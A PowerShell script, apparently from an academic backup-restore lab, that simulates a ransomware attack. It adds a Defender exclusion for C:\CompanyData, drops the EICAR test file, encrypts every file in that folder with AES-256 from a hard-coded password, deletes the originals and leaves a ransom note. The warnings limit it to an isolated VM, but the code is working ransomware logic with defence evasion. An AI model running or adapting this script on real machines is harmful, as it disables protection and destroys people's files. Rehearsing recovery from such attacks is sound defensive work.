<#
  =====================================================================
   03_attack_simulation.ps1   —   RANSOMWARE ATTACK SIMULATION (LAB)
  =====================================================================
   !!! EDUCATIONAL / ACADEMIC USE ONLY !!!
   Run ONLY on the isolated TARGET-PC lab VM (no Internet, VMnet2).
   This is a CONTROLLED, REVERSIBLE simulation: it uses AES with a
   hard-coded key and the harmless EICAR test string. It is NOT real
   malware and must NEVER be run on a production or personal machine.
  =====================================================================
   Run as Administrator.
#>

# --- A. Disable Defender on the target folder (so the simulation can run) ---
Add-MpPreference -ExclusionPath "C:\CompanyData"

# --- Incident reference time (T0) ---
$T0 = Get-Date
Write-Host "ATTACK START (T0): $T0" -ForegroundColor Red

# --- B. Drop the EICAR anti-malware TEST file (standard, harmless) ---
'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' |
    Out-File -Encoding ascii C:\CompanyData\Finance\tool.com

# --- C. Reversible AES-256 "encryption" of the data (.locked) ---
$pass = "Lab2026!"
$salt = [Text.Encoding]::UTF8.GetBytes("VeeamLabSalt")
$key  = (New-Object Security.Cryptography.Rfc2898DeriveBytes($pass,$salt,10000)).GetBytes(32)
Get-ChildItem C:\CompanyData -Recurse -File -Exclude *.com,*.locked,README_RESTORE_FILES.txt | ForEach-Object {
    $a = [Security.Cryptography.Aes]::Create(); $a.Key = $key; $iv = $a.IV
    $d = [IO.File]::ReadAllBytes($_.FullName)
    $e = $a.CreateEncryptor().TransformFinalBlock($d,0,$d.Length)
    [IO.File]::WriteAllBytes("$($_.FullName).locked", $iv + $e)
    Remove-Item $_.FullName -Force; $a.Dispose()
}

# --- D. Ransom note ---
@"
!!! LAB-SIMULATION - YOUR FILES HAVE BEEN ENCRYPTED !!!
All your files (.locked) are encrypted with AES-256.
This is a controlled academic simulation - Veeam Secure Restore project.
"@ | Out-File C:\CompanyData\README_RESTORE_FILES.txt

$Tend = Get-Date
Write-Host "ATTACK END (Tend): $Tend" -ForegroundColor Red
Write-Host ("Encrypted files: " + (Get-ChildItem C:\CompanyData -Recurse -Filter *.locked).Count) -ForegroundColor Yellow
